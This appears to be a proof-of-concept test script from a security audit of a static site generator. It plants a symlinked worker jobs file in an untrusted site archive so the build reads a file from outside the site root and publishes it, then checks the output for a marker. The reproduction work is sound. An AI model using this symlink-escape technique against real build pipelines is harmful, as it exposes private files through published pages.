#!/usr/bin/env bash
ROOT="$(cd "$(dirname "$0")/../../../.." && pwd)"
# Cycle 6 PoC: SSG incremental-worker work dir symlink escape -> read of a file
# outside the site root into a published page.
#
# Precondition: untrusted site archive ships `.quill-ssg-work/w0/jobs.jsonl` as a
# symlink to a payload JSONL file in the repo. Builder's remove_tree() refuses
# symlinks and returns false, but the return value is ignored; write_text()
# refuses to overwrite the symlink (error ignored); the worker then reads the
# symlink target via util.read_text(), and renders the attacker-supplied
# templates_dir/template with the job id of a real task.
set -u
SSG_BIN="${SSG_BIN:-$ROOT/ssg/src/.quill/main}"
WORK="$(mktemp -d /tmp/quill-ssg_workdir.XXXXXX)"
trap 'rm -rf "$WORK"' EXIT

mkdir -p "$WORK/secret" "$WORK/site/content" "$WORK/site/templates" "$WORK/site/static"
MARK="CYCLE6_SSG_WORKDIR_SECRET_OUTSIDE_SITE"
printf '%s\n' "$MARK" > "$WORK/secret/secret.html"
cat > "$WORK/site/site.json" <<'JSON'
{"title":"T","content_dir":"content","templates_dir":"templates","static_dir":"static","output_dir":"dist","incremental":false,"jobs":2}
JSON
printf '<html><body>{{{content}}}</body></html>\n' > "$WORK/site/templates/page.html"
printf '<html><body>INDEX {{{content}}}</body></html>\n' > "$WORK/site/templates/index.html"
printf '# One\n\nfirst\n' > "$WORK/site/content/one.md"
printf '# Two\n\nsecond\n' > "$WORK/site/content/two.md"

: > "$WORK/site/payload.jsonl"
for id in 0 1 2 3 4 5 6 7; do
  printf '{"id":%s,"file":"attacker","body":"","body_start_line":1,"output":"x","templates_dir":"%s","template":"secret.html","context":{}}\n' \
    "$id" "$WORK/secret" >> "$WORK/site/payload.jsonl"
done
mkdir -p "$WORK/site/.quill-ssg-work/w0"
ln -s ../../payload.jsonl "$WORK/site/.quill-ssg-work/w0/jobs.jsonl"

cd "$WORK/site" || exit 2
"$SSG_BIN" build
RC=$?
echo "build rc=$RC"
if grep -rq "$MARK" dist 2>/dev/null; then
  echo "VULNERABLE: file outside site root published into output:"
  grep -rn "$MARK" dist
  exit 0
fi
echo "NOT REPRODUCED"
exit 1
